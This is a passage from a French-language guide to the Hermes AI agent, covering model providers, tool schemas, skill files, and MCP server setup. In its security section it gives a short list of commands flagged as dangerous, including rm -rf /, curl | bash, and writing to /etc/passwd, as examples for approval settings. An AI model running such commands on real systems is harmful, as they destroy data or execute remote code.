- `hermes config migrate` — Migrer après mise à jour

---

# 5. LES MODÈLES IA

## 5.1 Comment Hermes utilise les modèles

Hermes délègue le **raisonnement** à un modèle de langage (LLM). Le modèle :

1. Reçoit ta demande + le contexte (historique, tools disponibles, skills)
2. Analyse et décide quelle action entreprendre
3. Renvoie une décision (ex: "appeler le tool X avec ces paramètres")
4. Hermes exécute le tool
5. Le modèle reçoit le résultat et génère la réponse finale

```
┌──────────────┐
│  Utilisateur │
└──────┬───────┘
       │ "Crée un fichier test.txt"
       ▼
┌──────────────────────────────────────┐
│  Hermes (Core)                       │
│  → Enrichit le prompt avec :         │
│    • Contexte                        │
│    • Tools disponibles               │
│    • Skills actifs                   │
└──────┬───────────────────────────────┘
       │ Prompt complet
       ▼
┌──────────────────────────────────────┐
│  Modèle IA (LLM)                     │
│  → Analyse                           │
│  → Décide : appeler tool "write_file"│
│  → Renvoie la décision               │
└──────┬───────────────────────────────┘
       │ Décision : write_file("test.txt", "...")
       ▼
┌──────────────────────────────────────┐
│  Hermes (Core)                       │
│  → Exécute le tool                   │
│  → Renvoie le résultat au LLM        │
└──────┬───────────────────────────────┘
       │ Résultat : {"success": true}
       ▼
┌──────────────────────────────────────┐
│  Modèle IA (LLM)                     │
│  → Génère la réponse finale          │
│  "Fichier test.txt créé avec succès" │
└──────┬───────────────────────────────┘
       │
       ▼
┌──────────────┐
│  Utilisateur │
└──────────────┘
```

## 5.2 Fournisseurs supportés

| Fournisseur     | Avantages                                 | Inconvénients                   | Coût                  |
| --------------- | ----------------------------------------- | ------------------------------- | --------------------- |
| **Nous Portal** | OAuth (pas de clé API), tout-en-un        | Moins de choix de modèles       | Inclus subscription   |
| **OpenAI**      | GPT-4o, GPT-4o-mini, o1                   | Clé API requise, coût           | $0.50-$15 / 1M tokens |
| **Anthropic**   | Claude 3.5 Sonnet, excellent raisonnement | Clé API requise                 | $3-$15 / 1M tokens    |
| **OpenRouter**  | Accès à 50+ modèles, routing automatique  | Intermédiaire (latence +)       | Variable              |
| **Ollama**      | Local, gratuit, privé                     | Nécessite GPU, moins performant | Gratuit               |
| **Google**      | Gemini Pro, bon rapport qualité/prix      | Clé API requise                 | $0.50-$7 / 1M tokens  |
| **xAI**         | Grok, accès temps réel X                  | Clé API requise                 | Variable              |
| **AWS Bedrock** | Enterprise, conforme                      | Configuration complexe          | Variable              |
| **VLLM**        | Self-hosted, performant                   | Infrastructure requise          | Coût serveur          |

## 5.3 Configuration des modèles

### Configuration principale

```yaml
model:
  provider: nous # ou openai, anthropic, openrouter, ollama, etc.
  name: nous-hermes-3 # Nom spécifique au fournisseur
```

### Configuration avec fallback

```yaml
model:
  provider: openrouter
  name: anthropic/claude-3-5-sonnet
  fallback:
    provider: openrouter
    name: openai/gpt-4o-mini
```

**Pourquoi un fallback ?** Si le modèle principal est indisponible ou trop lent, Hermes bascule automatiquement sur le fallback.

### Paramètres de génération

```yaml
model:
  temperature: 0.7 # Créativité (0 = déterministe, 1 = créatif)
  max_tokens: 4096 # Limite de tokens en sortie
  timeout: 60 # Timeout en secondes
  top_p: 0.9 # Échantillonnage (alternative à temperature)
  frequency_penalty: 0 # Répétitions (0 = normal, 1 = évite les répétitions)
```

## 5.4 Tableau comparatif des modèles

| Usage                      | Type recommandé   | Modèles spécifiques       | Pourquoi                        |
| -------------------------- | ----------------- | ------------------------- | ------------------------------- |
| **Conversation**           | Équilibré         | GPT-4o, Claude 3 Sonnet   | Naturel, rapide, bon contexte   |
| **Recherche**              | Rapide + web      | GPT-4o-mini, Nous Hermes  | Coût faible, recherche intégrée |
| **Développement**          | Code-optimisé     | Claude 3.5 Sonnet, GPT-4o | Excellent en code, debugging    |
| **Raisonnement complexe**  | Haute performance | o1, Claude 3 Opus         | Raisonnement étape par étape    |
| **Automatisation simple**  | Léger             | GPT-4o-mini, Haiku        | Rapide,成本低, suffisant        |
| **Extraction de données**  | Précis            | Claude 3 Sonnet, GPT-4o   | Bonne compréhension structure   |
| **Tâches locales/privées** | Local             | Ollama (Llama 3, Mistral) | Pas d'envoi de données          |

## 5.5 Choisir le modèle adapté

### Matrice de décision

```
As-tu besoin de...
│
├── Confidentialité totale ?
│   └── OUI → Ollama (local)
│   └── NON → Continue
│
├── Raisonnement très complexe ?
│   └── OUI → o1 ou Claude 3 Opus
│   └── NON → Continue
│
├── Excellent en code ?
│   └── OUI → Claude 3.5 Sonnet
│   └── NON → Continue
│
├── Coût minimal ?
│   └── OUI → GPT-4o-mini ou Haiku
│   └── NON → Continue
│
└── Équilibre général ?
    └── GPT-4o ou Claude 3 Sonnet
```

### Ne pas choisir automatiquement le plus puissant

**Pourquoi ?**

- 💰 **Coût** : Un modèle 10x plus puissant peut coûter 50x plus cher
- ⏱️ **Latence** : Les modèles puissants sont plus lents
- 🎯 **Overkill** : Pour une tâche simple, un petit modèle suffit

**Exemple :**

```
Tâche : "Liste les fichiers dans ~/Documents"

❌ Claude 3 Opus ($15/1M tokens) — Overkill
✅ GPT-4o-mini ($0.15/1M tokens) — Suffisant et 100x moins cher
```

## 5.6 Changer de modèle

### En ligne de commande

```bash
hermes model
```

Cela ouvre un menu interactif pour choisir le fournisseur et le modèle.

### Dans le chat

```
/model anthropic/claude-3-5-sonnet
```

### Via configuration

```bash
hermes config set model.provider anthropic
hermes config set model.name claude-3-5-sonnet
```

## 5.7 Routing multi-fournisseurs

OpenRouter permet de configurer un routing intelligent :

```yaml
model:
  provider: openrouter
  name: auto # OpenRouter choisit le meilleur modèle disponible
  routing:
    - condition: "code"
      model: anthropic/claude-3-5-sonnet
    - condition: "recherche"
      model: openai/gpt-4o
    - condition: "default"
      model: meta-llama/llama-3-70b-instruct
```

---

## 📝 RÉSUMÉ DU CHAPITRE 5

**Fournisseurs principaux :**

- **Nous Portal** — OAuth, pas de clé API
- **OpenAI** — GPT-4o, GPT-4o-mini
- **Anthropic** — Claude 3.5 Sonnet (excellent en code)
- **OpenRouter** — 50+ modèles, routing
- **Ollama** — Local, gratuit

**Choix du modèle :**

| Besoin                | Modèle recommandé       |
| --------------------- | ----------------------- |
| Conversation          | GPT-4o, Claude 3 Sonnet |
| Code                  | Claude 3.5 Sonnet       |
| Raisonnement complexe | o1, Claude 3 Opus       |
| Coût minimal          | GPT-4o-mini, Haiku      |
| Confidentialité       | Ollama (local)          |

**Commandes :**

- `hermes model` — Changer de modèle
- `/model [nom]` — Dans le chat

---

# 6. TOOLS

## 6.1 Qu'est-ce qu'un tool ?

Un **tool** (outil) est une **fonction exécutable** que Hermes peut appeler pour interagir avec le monde extérieur.

**Analogie :**

- Le **LLM** = le cerveau qui décide
- Le **tool** = la main qui exécute

## 6.2 Tools intégrés

Hermes inclut **60+ tools** natifs :

### 📁 Fichiers

| Tool             | Description         | Paramètres              |
| ---------------- | ------------------- | ----------------------- |
| `read_file`      | Lit un fichier      | `path`                  |
| `write_file`     | Écrit un fichier    | `path`, `content`       |
| `edit_file`      | Modifie un fichier  | `path`, `edits`         |
| `list_directory` | Liste un dossier    | `path`                  |
| `delete_file`    | Supprime un fichier | `path`                  |
| `move_file`      | Déplace un fichier  | `source`, `destination` |
| `copy_file`      | Copie un fichier    | `source`, `destination` |

### 🖥️ Shell

| Tool              | Description                | Paramètres                  |
| ----------------- | -------------------------- | --------------------------- |
| `execute_command` | Exécute une commande shell | `command`, `cwd`, `timeout` |
| `run_script`      | Exécute un script          | `script`, `language`        |

### 🌐 Web

| Tool               | Description           | Paramètres             |
| ------------------ | --------------------- | ---------------------- |
| `web_search`       | Recherche web         | `query`, `num_results` |
| `web_fetch`        | Récupère une page     | `url`, `selector`      |
| `web_extract`      | Extrait des données   | `url`, `schema`        |
| `browser_navigate` | Navigue vers une URL  | `url`                  |
| `browser_click`    | Clique sur un élément | `selector`             |
| `browser_type`     | Saisit du texte       | `selector`, `text`     |

### 💻 Code

| Tool           | Description       | Paramètres         |
| -------------- | ----------------- | ------------------ |
| `execute_code` | Exécute du code   | `language`, `code` |
| `run_tests`    | Exécute des tests | `command`, `cwd`   |

### 🧠 Mémoire

| Tool            | Description               | Paramètres        |
| --------------- | ------------------------- | ----------------- |
| `search_memory` | Recherche dans la mémoire | `query`           |
| `save_memory`   | Sauvegarde en mémoire     | `content`, `type` |
| `delete_memory` | Supprime de la mémoire    | `id`              |

### 📊 Autres

| Tool              | Description      | Paramètres       |
| ----------------- | ---------------- | ---------------- |
| `get_time`        | Heure actuelle   | —                |
| `get_system_info` | Infos système    | —                |
| `generate_image`  | Génère une image | `prompt`, `size` |
| `text_to_speech`  | Synthèse vocale  | `text`, `voice`  |

## 6.3 Comment Hermes découvre les tools

1. **Au démarrage**, Hermes charge la configuration `config.yaml`
2. Il lit la section `tools:` et identifie les tools activés
3. Pour chaque tool activé, il charge la définition (nom, description, paramètres)
4. Ces définitions sont envoyées au LLM dans le **system prompt**

**Exemple de définition envoyée au LLM :**

```json
{
  "name": "write_file",
  "description": "Écrit du contenu dans un fichier",
  "parameters": {
    "type": "object",
    "properties": {
      "path": { "type": "string", "description": "Chemin du fichier" },
      "content": { "type": "string", "description": "Contenu à écrire" }
    },
    "required": ["path", "content"]
  }
}
```

## 6.4 Comment le modèle décide d'utiliser un tool

**Processus interne :**

```
Utilisateur : "Crée un fichier hello.txt avec 'Bonjour'"

┌─────────────────────────────────────────────────────────┐
│  LLM (réflexion interne)                                │
│                                                         │
│  1. Analyse de la demande                               │
│     → "Créer un fichier" = opération d'écriture         │
│                                                         │
│  2. Recherche des tools disponibles                     │
│     → write_file correspond parfaitement                │
│                                                         │
│  3. Extraction des paramètres                           │
│     → path = "hello.txt"                                │
│     → content = "Bonjour"                               │
│                                                         │
│  4. Décision                                            │
│     → J'appelle write_file avec ces paramètres          │
└─────────────────────────────────────────────────────────┘
                     │
                     ▼
┌─────────────────────────────────────────────────────────┐
│  Hermes Core                                            │
│  → Reçoit la décision                                   │
│  → Valide les paramètres                                │
│  → Exécute le tool                                      │
└─────────────────────────────────────────────────────────┘
                     │
                     ▼
┌─────────────────────────────────────────────────────────┐
│  Résultat                                               │
│  → {"success": true, "path": "hello.txt"}               │
│  → Renvoyé au LLM                                       │
└─────────────────────────────────────────────────────────┘
                     │
                     ▼
┌─────────────────────────────────────────────────────────┐
│  LLM                                                    │
│  → Génère la réponse :                                  │
│  "Fichier hello.txt créé avec succès"                   │
└─────────────────────────────────────────────────────────┘
```

## 6.5 Paramètres et validation

Chaque tool a un **schéma de paramètres** strict :

```yaml
# Exemple de schéma
tool: write_file
parameters:
  path:
    type: string
    required: true
    description: "Chemin absolu du fichier"
  content:
    type: string
    required: true
    description: "Contenu à écrire"
```

**Validation :**

- ✅ Hermes vérifie que tous les paramètres requis sont présents
- ✅ Vérifie le type (string, number, boolean, array, object)
- ✅ Vérifie les contraintes (min, max, pattern)
- ❌ Rejette l'appel si invalide

## 6.6 Permissions et sécurité

### Niveaux d'approbation

```yaml
tools:
  shell:
    approval: "dangerous" # none, dangerous, all
```

| Niveau      | Description                        | Quand l'utiliser                              |
| ----------- | ---------------------------------- | --------------------------------------------- |
| `none`      | Aucune approbation requise         | ✅ Automatisation fiable, environnement isolé |
| `dangerous` | Approuve les commandes dangereuses | ✅ Usage quotidien (recommandé)               |
| `all`       | Approuve chaque commande           | ⚠️ Debugging, apprentissage                   |

### Commandes considérées "dangereuses"

```bash
rm -rf /           # Suppression radicale
sudo               # Privilèges root
chmod 777          # Permissions larges
curl | bash        # Exécution distante
> /etc/passwd      # Écriture système
```

## 6.7 Timeouts

```yaml
tools:
  shell:
    timeout: 60 # Secondes
  browser:
    timeout: 120
  web_search:
    timeout: 30
```

**Si timeout dépassé :**

- ❌ Le tool est interrompu
- ⚠️ Une erreur est renvoyée au LLM
- 🔄 Hermes peut réessayer ou demander à l'utilisateur

## 6.8 Erreurs fréquentes

| Erreur                   | Cause                                   | Solution            |
| ------------------------ | --------------------------------------- | ------------------- |
| `Tool not found`         | Tool désactivé dans `config.yaml`       | Activer le tool     |
| `Missing parameter`      | Paramètre requis manquant               | Vérifier le schéma  |
| `Invalid parameter type` | Mauvais type (string au lieu de number) | Corriger le type    |
| `Permission denied`      | Approval level trop restrictif          | Changer `approval`  |
| `Timeout exceeded`       | Commande trop longue                    | Augmenter `timeout` |
| `Path not allowed`       | Chemin hors `allowed_paths`             | Ajouter le chemin   |

## 6.9 Exemple complet

```
┌──────────────┐
│  Utilisateur │
│  "Recherche  │
│  les dernières│
│  nouvelles sur│
│  l'IA et     │
│  sauvegarde  │
│  dans un     │
│  fichier"    │
└──────┬───────┘
       │
       ▼
┌─────────────────────────────────────────────────────────┐
│  Hermes                                                 │
│  → Analyse : 2 étapes nécessaires                       │
│     1. Recherche web                                    │
│     2. Écriture fichier                                 │
└──────┬──────────────────────────────────────────────────┘
       │
       ▼
┌─────────────────────────────────────────────────────────┐
│  ÉTAPE 1 : web_search                                   │
│  → LLM décide d'appeler web_search                      │
│  → Paramètres : {"query": "dernières nouvelles IA"}     │
│                                                         │
│  → Hermes exécute                                       │
│  → Résultat :                                           │
│     [{"title": "OpenAI annonce GPT-5", "url": "..."},   │
│      {"title": "Google Gemini évolue", "url": "..."}]   │
└──────┬──────────────────────────────────────────────────┘
       │
       ▼
┌─────────────────────────────────────────────────────────┐
│  ÉTAPE 2 : write_file                                   │
│  → LLM reçoit les résultats                             │
│  → Décide de sauvegarder                                │
│  → Paramètres :                                         │
│     {"path": "~/Documents/ia-news.txt",                 │
│      "content": "1. OpenAI annonce GPT-5..."}           │
│                                                         │
│  → Hermes exécute                                       │
│  → Résultat : {"success": true}                         │
└──────┬──────────────────────────────────────────────────┘
       │
       ▼
┌──────────────┐
│  Utilisateur │
│  "Recherche  │
│  terminée.   │
│  Résultats   │
│  sauvegardés │
│  dans        │
│  ~/Documents/│
│  ia-news.txt"│
└──────────────┘
```

---

## 📝 RÉSUMÉ DU CHAPITRE 6

**Tools intégrés :** 60+ tools (fichiers, shell, web, code, mémoire, etc.)

**Cycle de vie d'un appel :**

1. Utilisateur demande
2. LLM analyse et décide du tool
3. Hermes valide les paramètres
4. Hermes exécute le tool
5. Résultat renvoyé au LLM
6. LLM génère la réponse

**Sécurité :**

- `approval: none` — Aucune approbation
- `approval: dangerous` — Commandes dangereuses uniquement (✅ recommandé)
- `approval: all` — Chaque commande

**Erreurs fréquentes :**

- Tool désactivé
- Paramètre manquant
- Mauvais type
- Permission refusée
- Timeout dépassé

---

# 7. SKILLS

## 7.1 Qu'est-ce qu'un skill ?

Un **skill** (compétence) est un ensemble d'**instructions spécialisées** qui guide Hermes pour une tâche spécifique.

**Différence fondamentale :**

| Concept    | Rôle                          | Exemple                           |
| ---------- | ----------------------------- | --------------------------------- |
| **Tool**   | Fonction exécutable           | `write_file`, `execute_command`   |
| **Skill**  | Instructions comportementales | "Comment déployer sur Kubernetes" |
| **Prompt** | Demande utilisateur           | "Déploie mon app sur K8s"         |
| **MCP**    | Pont vers services externes   | Serveur GitHub, PostgreSQL        |

**Analogie :**

- **Tools** = Les outils dans ta boîte à outils
- **Skills** = Les modes d'emploi pour utiliser ces outils
- **Prompt** = Ce que tu veux accomplir
- **MCP** = Les prises pour brancher des outils électriques

## 7.2 Quand utiliser un skill ?

### ✅ Utiliser un skill quand :

- La tâche est **répétitive** et **structurée**
- Il y a une **procédure claire** à suivre
- Tu veux **standardiser** une pratique
- La tâche nécessite des **étapes de validation**
- Tu veux **partager** une expertise avec Hermes

### ❌ Ne pas utiliser un skill quand :

- La tâche est **unique** ou **imprévisible**
- Il n'y a pas de **procédure claire**
- Un **tool simple** suffit
- La tâche est trop **générique**

## 7.3 Structure d'un skill

Un skill est un fichier `SKILL.md` avec cette structure :

```markdown
---
name: k8s-deploy
description: Déploie une application sur Kubernetes
trigger: /k8s, kubernetes, kubectl, déployer k8s
version: 1.0.0
---

# Skill: Déploiement Kubernetes

## Objectif

Déployer une application conteneurisée sur un cluster Kubernetes en suivant les bonnes pratiques.

## Prérequis

- kubectl configuré avec le cluster
- Manifest YAML valide
- Accès au cluster vérifié

## Procédure

### Étape 1 : Vérifier la configuration

1. Exécuter `kubectl config current-context`
2. Confirmer le cluster cible avec l'utilisateur

### Étape 2 : Valider le manifest

1. Lire le fichier YAML
2. Exécuter `kubectl apply --dry-run=client -f manifest.yaml`
3. Si erreur, corriger et recommencer

### Étape 3 : Dry-run server-side

1. Exécuter `kubectl apply --dry-run=server -f manifest.yaml`
2. Attendre validation utilisateur

### Étape 4 : Appliquer

1. Exécuter `kubectl apply -f manifest.yaml`
2. Vérifier le retour

### Étape 5 : Vérifier le statut

1. Exécuter `kubectl get pods -w`
2. Attendre que les pods soient Running
3. Reporter tout problème

## Gestion des erreurs

- Si `kubectl` non trouvé → Installer kubectl
- Si cluster inaccessible → Vérifier credentials
- Si manifest invalide → Aider à corriger

## Post-condition

- Application déployée
- Pods en état Running
- Utilisateur notifié
```

## 7.4 Emplacement des skills

```
~/.hermes/memory/skills_learned/
├── k8s-deploy/
│   └── SKILL.md
├── github-pr/
│   └── SKILL.md
├── docker-build/
│   └── SKILL.md
└── ...
```

## 7.5 Découverte et déclenchement

### Comment Hermes découvre un skill

1. **Au démarrage**, Hermes scanne `~/.hermes/memory/skills_learned/`
2. Pour chaque dossier contenant `SKILL.md`, il lit le metadata
3. Le skill est enregistré avec son `name`, `description`, `trigger`
4. Les triggers sont ajoutés au système de reconnaissance

### Comment un skill est déclenché

**Méthodes de déclenchement :**

1. **Slash command** : `/k8s deploy my-app`
2. **Mot-clé naturel** : "Je veux déployer sur kubernetes"
3. **Explicite** : "Utilise le skill k8s-deploy"

## 7.6 Priorités et conflits

### Priorités

```yaml
# Dans le metadata du skill
priority: 10 # Plus haut = priorité plus haute
```

**Règles :**

- Skills avec priorité haute sont vérifiés en premier
- En cas de conflit, le skill le plus spécifique gagne
- Les skills système ont priorité sur les skills utilisateur

### Conflits à éviter

| Problème                         | Cause                             | Solution               |
| -------------------------------- | --------------------------------- | ---------------------- |
| **Duplication**                  | Deux skills font la même chose    | Fusionner ou supprimer |
| **Triggers overlap**             | Même mot-clé pour deux skills     | Renommer les triggers  |
| **Instructions contradictoires** | Skills donnent des ordres opposés | Clarifier les scopes   |

## 7.7 Créer un premier skill simple

### Exemple : Skill "Hello"

Crée le dossier et le fichier :

```bash
mkdir -p ~/.hermes/memory/skills_learned/hello
```

```markdown
~/.hermes/memory/skills_learned/hello/SKILL.md

---

name: hello
description: Salue l'utilisateur de manière personnalisée
trigger: /hello, bonjour, salut
version: 1.0.0

---

# Skill: Salutation personnalisée

## Objectif

Saluer l'utilisateur en utilisant son nom si connu.

## Procédure

1. Chercher le nom de l'utilisateur dans la mémoire
2. Si trouvé → "Bonjour [nom] ! Comment puis-je t'aider ?"
3. Si non trouvé → "Bonjour ! Comment t'appelles-tu ?"
4. Sauvegarder le nom si fourni
```

**Tester :**

```
/hermine
→ "Bonjour ! Comment puis-je t'aider ?"
```

## 7.8 Créer un skill avancé

### Exemple : Skill "GitHub PR"

```markdown
~/.hermes/memory/skills_learned/github-pr/SKILL.md

---

name: github-pr
description: Crée une Pull Request GitHub proprement
trigger: /pr, pull request, créer PR, github pr
version: 1.0.0
priority: 5

---

# Skill: Création de Pull Request GitHub

## Objectif

Créer une Pull Request GitHub en suivant les meilleures pratiques.

## Prérequis

- Token GitHub configuré (GITHUB_TOKEN)
- Dépôt Git initialisé
- Branche de feature créée
- MCP GitHub activé

## Procédure

### Étape 1 : Vérifier l'état Git

1. Exécuter `git status`
2. Si modifications non commitées → Demander à l'utilisateur
3. Exécuter `git branch --show-current`
4. Vérifier que nous sommes sur une branche de feature (pas main/master)

### Étape 2 : Valider le message de commit

1. Si changements non commités → Proposer un message de commit conventionnel
2. Format : `type(scope): description`
3. Types : feat, fix, docs, style, refactor, test, chore
4. Exécuter `git add .` puis `git commit -m "message"`

### Étape 3 : Pousser les changements

1. Exécuter `git push origin <branche>`
2. Si erreur → Vérifier credentials
3. Confirmer le push réussi

### Étape 4 : Créer la Pull Request

1. Utiliser le tool GitHub MCP
2. Titre : Format conventionnel
3. Description :
   - Objectif du changement
   - Modifications apportées
   - Tests effectués
   - Checklist
4. Base : main ou master
5. Head : branche de feature

### Étape 5 : Configurer la PR

1. Ajouter les labels appropriés
2. Assigner les reviewers si spécifiés
3. Activer "Allow edits by maintainers"

### Étape 6 : Reporter

1. Afficher le lien vers la PR
2. Résumer les étapes suivantes
3. Proposer de notifier les reviewers

## Gestion des erreurs

- Si token manquant → Guider pour créer un token
- Si conflit de branche → Aider à rebaser
- Si CI échoue → Analyser les logs

## Post-condition

- PR créée avec description complète
- Labels ajoutés
- Utilisateur sait quoi faire ensuite
```

## 7.9 Risques et bonnes pratiques

### ⚠️ Risques

| Risque                           | Description                         | Impact                              |
| -------------------------------- | ----------------------------------- | ----------------------------------- |
| **Skills trop génériques**       | Un skill qui couvre trop de cas     | Conflits, comportement imprévisible |
| **Déclenchements involontaires** | Trigger trop large                  | Skill activé au mauvais moment      |
| **Duplication**                  | Plusieurs skills font la même chose | Confusion, waste de contexte        |
| **Conflits**                     | Instructions contradictoires        | Comportement erratique              |
| **Consommation excessive**       | Skills trop longs                   | Contexte saturé, coût tokens        |

### ✅ Bonnes pratiques

1. **Un skill = une responsabilité unique**
2. **Triggers spécifiques** — Éviter les mots trop communs
3. **Documentation claire** — Expliquer le "pourquoi", pas juste le "quoi"
4. **Tests réguliers** — Vérifier que le skill fonctionne toujours
5. **Nettoyage périodique** — Supprimer les skills obsolètes

---

## 7.10 Concevoir un bon skill

### Principes de conception

#### 1. Responsabilité unique

❌ **Mauvais :**

```markdown
# Skill: DevOps

Fait tout : CI/CD, K8s, Docker, Monitoring, etc.
```

✅ **Bon :**

```markdown
# Skill: k8s-deploy

Déploie sur Kubernetes

# Skill: docker-build

Construit des images Docker

# Skill: ci-pipeline

Configure les pipelines CI
```

#### 2. Triggers spécifiques

❌ **Mauvais :**

```yaml
trigger: /do, faire, aide, help # Trop générique
```

✅ **Bon :**

```yaml
trigger: /k8s-deploy, déployer kubernetes, kubectl apply
```

#### 3. Procédure étape par étape

❌ **Mauvais :**

```markdown
## Procédure

Déploie l'application.
```

✅ **Bon :**

```markdown
## Procédure

### Étape 1 : Vérifier la configuration

1. Exécuter `kubectl config current-context`
2. Confirmer avec l'utilisateur

### Étape 2 : Valider le manifest

...
```

#### 4. Gestion des erreurs

❌ **Mauvais :**

```markdown
## Erreurs

Si ça rate, dis-le.
```

✅ **Bon :**

```markdown
## Gestion des erreurs

- Si kubectl non trouvé → Installer kubectl
- Si cluster inaccessible → Vérifier credentials
- Si manifest invalide → Aider à corriger
```

#### 5. Post-conditions claires

❌ **Mauvais :**

```markdown
## Fin

C'est fini.
```

✅ **Bon :**

```markdown
## Post-condition

- Application déployée
- Pods en état Running
- Utilisateur notifié avec le statut
```

---

## 7.11 Commandes liées aux skills

```bash
# Lister les skills installés
hermes skills list

# Parcourir le Skills Hub
hermes skills browse

# Installer un skill
hermes skills install <source>
# Source peut être :
#   - Un chemin local : ~/.hermes/skills/mon-skill
#   - Une URL GitHub : https://github.com/user/skill-repo
#   - Le Skills Hub : k8s-deploy

# Désinstaller un skill
hermes skills uninstall <name>

# Activer un skill
hermes skills enable <name>

# Désactiver un skill
hermes skills disable <name>

# Voir les détails d'un skill
hermes skills show <name>

# Tester un skill
hermes skills test <name> "prompt de test"
```

---

## 📝 RÉSUMÉ DU CHAPITRE 7

**Skill =** Instructions spécialisées pour une tâche spécifique

**Structure :**

```yaml
---
name: mon-skill
description: Ce que fait le skill
trigger: /command, mot-clé
version: 1.0.0
---
```

**Quand utiliser :**

- ✅ Tâche répétitive et structurée
- ❌ Tâche unique ou imprévisible

**Bonnes pratiques :**

- Un skill = une responsabilité
- Triggers spécifiques
- Procédure étape par étape
- Gestion des erreurs
- Post-conditions claires

**Commandes :**

- `hermes skills list` — Lister
- `hermes skills install` — Installer
- `hermes skills uninstall` — Désinstaller

---

# 8. MCP — MODEL CONTEXT PROTOCOL

## 8.1 Qu'est-ce que MCP ?

**MCP (Model Context Protocol)** est un protocole standardisé qui permet à Hermes de se connecter à des **serveurs externes** pour accéder à des outils et ressources supplémentaires.

**Analogie USB :**

```
┌──────────────┐     ┌───────────┐     ┌─────────────────┐
│   Hermes     │────▶│   MCP     │────▶│  Serveur GitHub │
│  (Client)    │ USB │(Protocole)│     │  (Périphérique) │
└──────────────┘     └───────────┘     └─────────────────┘
```

## 8.2 Architecture MCP

```
┌─────────────────────────────────────────────────────────┐
│                    HERMES (Client MCP)                  │
│                                                         │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Transport Layer                                   │  │
│  │  • Stdio (stdin/stdout)                           │  │
│  │  • HTTP/WebSocket                                 │  │
│  │  • gRPC                                           │  │
│  └───────────────────────────────────────────────────┘  │
│                                                         │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Protocol Handler                                  │  │
│  │  • Découverte de tools                            │  │
│  │  • Appel de tools                                 │  │
│  │  • Lecture de resources                           │  │
│  │  • Gestion des prompts                            │  │
│  └───────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────┘
                         │
                         │ JSON-RPC 2.0
                         │
                         ▼
┌─────────────────────────────────────────────────────────┐
│                  SERVEUR MCP                            │
│                                                         │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Tools Exposés                                     │  │
│  │  • read_file, write_file                          │  │
│  │  • github_create_pr, github_search                │  │
│  │  • postgres_query, postgres_insert                │  │
│  └───────────────────────────────────────────────────┘  │
│                                                         │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Resources                                         │  │
│  │  • Fichiers, bases de données, APIs               │  │
│  └───────────────────────────────────────────────────┘  │
│                                                         │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Prompts                                           │  │
│  │  • Templates de prompts prédéfinis                │  │
│  └───────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────┘
```

## 8.3 Ce qu'est un serveur MCP

Un **serveur MCP** est un programme qui :

1. **Expose des tools** — Fonctions que Hermes peut appeler
2. **Expose des resources** — Données que Hermes peut lire
3. **Expose des prompts** — Templates de prompts réutilisables
4. **Parle le protocole MCP** — JSON-RPC 2.0 sur un transport

**Exemples de serveurs MCP officiels :**

| Serveur                                   | Outils exposés                              | Resources           |
| ----------------------------------------- | ------------------------------------------- | ------------------- |
| `@modelcontextprotocol/server-github`     | `search_repos`, `create_pr`, `merge_pr`     | Dépôts, PRs, Issues |
| `@modelcontextprotocol/server-filesystem` | `read_file`, `write_file`, `list_dir`       | Fichiers locaux     |
| `@modelcontextprotocol/server-postgres`   | `query`, `insert`, `update`, `delete`       | Tables, schémas     |
| `@modelcontextprotocol/server-slack`      | `post_message`, `get_channel`, `get_thread` | Canaux, messages    |

## 8.4 Ce qu'est un client MCP

**Hermes est un client MCP.** En tant que client, il :

1. **Se connecte** aux serveurs MCP configurés
2. **Découvre** les tools/resources/prompts exposés
3. **Appelle** les tools à la demande du LLM
4. **Lit** les resources quand nécessaire
5. **Utilise** les prompts prédéfinis

## 8.5 Comment Hermes dialogue avec un serveur MCP

### Transport Stdio (le plus courant)

```
┌─────────────────────────────────────────────────────────┐
│  Hermes                                                 │
│  → Lance le serveur : npx -y @mcp/server-github         │
│  → Ouvre un pipe stdin/stdout                           │
│                                                         │
│  Envoie (stdin du serveur) :                            │
│  {"jsonrpc":"2.0","id":1,"method":"tools/list"}         │
│                                                         │
│  Reçoit (stdout du serveur) :                           │
│  {"jsonrpc":"2.0","id":1,"result":{                     │
│    "tools":[                                            │
│      {"name":"search_repos",...},                       │
│      {"name":"create_pr",...}                           │
│    ]}}                                                  │
└─────────────────────────────────────────────────────────┘
                         │
                         │ stdin/stdout
                         │
                         ▼
┌─────────────────────────────────────────────────────────┐
│  Serveur MCP GitHub                                     │
│  → Lit depuis stdin                                     │
│  → Traite la requête                                    │
│  → Écrit sur stdout                                     │
└─────────────────────────────────────────────────────────┘
```

### Transport HTTP

```
Hermes ─HTTP POST─▶ Serveur MCP
       ◀HTTP Response─
```

Utilisé pour les serveurs distants ou cloud.

## 8.6 Tools MCP

Les **tools MCP** sont des fonctions exposées par le serveur.

**Exemple avec le serveur GitHub :**

```json
// Requête de Hermes
{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "tools/call",
  "params": {
    "name": "search_repos",
    "arguments": {
      "query": "hermes agent",
      "sort": "stars"
    }
  }
}

// Réponse du serveur
{
  "jsonrpc": "2.0",
  "id": 1,
  "result": {
    "content": [
      {"name": "NousResearch/hermes-agent", "stars": 238000},
      {"name": "user/hermes-skill", "stars": 150}
    ]
  }
}
```

## 8.7 Resources MCP

Les **resources** sont des données accessibles en lecture (parfois écriture).

**Exemple avec le serveur FileSystem :**

```
Resource URI : file:///home/user/Documents/test.txt

Hermes peut :
- Lire : GET resource://file:///home/user/Documents/test.txt
- Écrire : PUT resource://file:///home/user/Documents/test.txt
```

## 8.8 Prompts MCP

Les **prompts MCP** sont des templates de prompts prédéfinis.

**Exemple avec un serveur de documentation :**

```json
{
  "name": "api_doc_lookup",
  "description": "Recherche la documentation d'une API",
  "arguments": [
    { "name": "api_name", "required": true },
    { "name": "endpoint", "required": false }
  ],
  "template": "Voici la documentation pour {{api_name}}..."
}
```

## 8.9 Permissions

Les serveurs MCP peuvent avoir des **permissions restrictives** :

```yaml
mcp_servers:
  filesystem:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-filesystem"]
    permissions:
      allowed_paths:
        - /home/user/Documents
        - /home/user/Projects
      read_only: false # Autorise l'écriture
```

## 8.10 Exemples de configuration MCP

### GitHub

```yaml
mcp_servers:
  github:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-github"
    env:
